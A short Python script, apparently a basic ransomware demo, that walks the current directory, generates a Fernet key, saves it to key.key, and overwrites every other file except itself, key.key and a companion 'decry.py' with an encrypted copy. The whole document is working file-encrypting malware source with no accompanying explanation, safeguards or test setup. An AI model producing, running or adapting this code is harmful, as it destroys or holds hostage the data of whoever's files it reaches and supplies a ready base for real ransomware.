import os 
from cryptography.fernet import Fernet

files = []

for file in os.listdir():
	if file == "app.py" or file == "key.key" or file == "decry.py":
		continue
	if os.path.isfile(file):
		files.append(file)

key = Fernet.generate_key()
with open("key.key", "wb") as file:
	file.write(key)

cipher = Fernet(key)

for file in files:
	with open(file, "rb") as thefile:
		contents = thefile.read()
	encrypted_contents = cipher.encrypt(contents)
	with open(file, "wb") as thefile:
		thefile.write(encrypted_contents)

